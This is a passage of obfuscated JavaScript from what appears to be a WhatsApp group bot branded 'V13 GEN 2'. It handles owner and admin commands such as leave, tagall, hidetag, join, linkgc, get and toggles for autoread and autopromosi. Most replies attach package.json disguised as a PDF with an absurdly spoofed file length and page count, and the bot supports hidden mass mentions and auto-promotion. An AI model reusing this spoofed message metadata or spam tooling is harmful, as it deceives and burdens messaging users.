                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
        }
        break;
      case 'leave':
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          await _0x160d38.reply("Baik, Saya Akan Keluar Dari Grup Ini");
          await _0x117921(0xfa0);
          await _0x5e8bb6.groupLeave(_0x160d38.chat);
        }
        break;
      case "resetlinkgc":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x160d38.isBotAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.botAdmin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          await _0x5e8bb6.groupRevokeInvite(_0x160d38.chat);
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': "Berhasil mereset link grup ✅",
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case 'tagall':
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff && !_0x160d38.isAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.admin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "pesannya" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x168def = _0x316a70 + "\n\n";
          let _0x4c17a1 = await _0x160d38.metadata.participants.map(_0x3bbfe4 => _0x3bbfe4.id).filter(_0x563e7e => _0x563e7e !== _0x138973 && _0x563e7e !== _0x160d38.sender);
          await _0x4c17a1.forEach(_0x1ff3eb => {
            _0x168def += '@' + _0x1ff3eb.split('@')[0x0] + "\n";
          });
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x168def,
            'mentions': [..._0x4c17a1]
          }, {
            'quoted': _0x160d38
          });
        }
        break;
      case "linkgc":
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x160d38.isBotAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.botAdmin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          const _0x573844 = "https://chat.whatsapp.com/" + (await _0x5e8bb6.groupInviteCode(_0x160d38.chat));
          var _0x180c5c = "\n" + _0x573844 + "\n";
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x180c5c,
            'matchedText': '' + _0x573844
          }, {
            'quoted': _0x160d38
          });
        }
        break;
      case 'ht':
      case 'hidetag':
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff && !_0x160d38.isAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.admin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "pesannya" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x5822e3 = _0x160d38.metadata.participants.map(_0x20f4df => _0x20f4df.id);
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x316a70,
            'mentions': [..._0x5822e3]
          }, {
            'quoted': _0x160d38
          });
        }
        break;
      case "joingc":
      case "join":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + 'linkgcnya' + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70.includes("chat.whatsapp.com")) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Link tautan tidak valid",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x28e803 = _0x316a70.split("https://chat.whatsapp.com/")[0x1];
          let _0x5496f8 = await _0x5e8bb6.groupAcceptInvite(_0x28e803);
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': "Berhasil bergabung ke dalam grup " + _0x5496f8,
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "get":
      case 'g':
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "https://example.com" + "\n");
          }
          let _0x16cecb = await _0xbee971(_0x316a70);
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': JSON.stringify(_0x16cecb, null, 0x2),
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "joinch":
      case "joinchannel":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70 && !_0x160d38.quoted) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "linkchnya" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70.includes("https://whatsapp.com/channel/") && !_0x160d38.quoted.text.includes("https://whatsapp.com/channel/")) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Link tautan tidak valid",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x2c61dd = _0x160d38.quoted ? _0x160d38.quoted.text.split("https://whatsapp.com/channel/")[0x1] : _0x316a70.split("https://whatsapp.com/channel/")[0x1];
          let _0x13a76f = await _0x5e8bb6.newsletterMetadata("invite", _0x2c61dd);
          await _0x5e8bb6.newsletterFollow(_0x13a76f.id);
          _0x160d38.reply("\n*Berhasil join channel whatsapp ✅*\n* Nama channel : *" + _0x13a76f.name + "*\n* Total pengikut : *" + (_0x13a76f.subscribers + 0x1) + "*\n");
        }
        break;
      case "autoread":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + 'on/off' + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0xadbc6e = _0x316a70.toLowerCase();
          if (_0xadbc6e == 'on') {
            if (global.db.settings.autoread == true) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "*Autoread* sudah aktif!",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            global.db.settings.autoread = true;
            return _0x160d38.reply("Berhasil menyalakan *autoread*");
          } else {
            if (_0xadbc6e == 'off') {
              if (global.db.settings.autoread == false) {
                return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'text': "*Autoread* tidak aktif!",
                  'contextInfo': {
                    'document': fs.readFileSync('./package.json'),
                    'filename': "depayy",
                    'mimetype': "application/pdf",
                    'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                    'pageCount': 0xa675d7,
                    'mentionedJid': [_0x160d38.sender],
                    'externalAdReply': {
                      'showAdAttribution': true,
                      'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                      'body': '☀',
                      'previewType': "PHOTO",
                      'thumbnail': _0x65189a,
                      'sourceUrl': ''
                    }
                  }
                }, {
                  'quoted': _0x1b4be7
                });
              }
              global.db.settings.autoread = false;
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Berhasil mematikan *autoread*",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            } else {
              return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n");
            }
          }
        }
        break;
      case "autopromosi":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x53616e = _0x316a70.toLowerCase();
          if (_0x53616e == 'on') {
            if (global.db.settings.autopromosi == true) {
              return _0x160d38.reply("*Autopromosi* sudah aktif!");
            }
            global.db.settings.autopromosi = true;
            return _0x160d38.reply("Berhasil menyalakan *autopromosi*");
          } else {
            if (_0x53616e == "off") {
              if (global.db.settings.autopromosi == false) {
                return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'text': "*Autopromosi* tidak aktif!",
                  'contextInfo': {
                    'document': fs.readFileSync('./package.json'),
                    'filename': "depayy",
                    'mimetype': "application/pdf",
                    'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                    'pageCount': 0xa675d7,
                    'mentionedJid': [_0x160d38.sender],
                    'externalAdReply': {
                      'showAdAttribution': true,
                      'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                      'body': '☀',
                      'previewType': "PHOTO",
                      'thumbnail': _0x65189a,
                      'sourceUrl': ''
                    }
                  }
                }, {
                  'quoted': _0x1b4be7
                });
              }
              global.db.settings.autopromosi = false;
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Berhasil mematikan *autopromosi*",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            } else {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          }
        }
        break;
      case "autotyping":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x371995 = _0x316a70.toLowerCase();
          if (_0x371995 == 'on') {
            if (global.db.settings.autotyping == true) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "*Autotyping* sudah aktif!",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            global.db.settings.autotyping = true;
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Berhasil menyalakan *autotyping*",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            if (_0x371995 == "off") {
              if (global.db.settings.autotyping == false) {
                return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'text': "*Autotyping* tidak aktif!",
                  'contextInfo': {
                    'document': fs.readFileSync('./package.json'),
                    'filename': "depayy",
                    'mimetype': "application/pdf",
                    'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                    'pageCount': 0xa675d7,
                    'mentionedJid': [_0x160d38.sender],
                    'externalAdReply': {
                      'showAdAttribution': true,
                      'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                      'body': '☀',
                      'previewType': "PHOTO",
                      'thumbnail': _0x65189a,
                      'sourceUrl': ''
                    }
                  }
                }, {
                  'quoted': _0x1b4be7
                });
              }
              global.db.settings.autotyping = false;
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Berhasil mematikan *autotyping*",
                'contextInfo': {
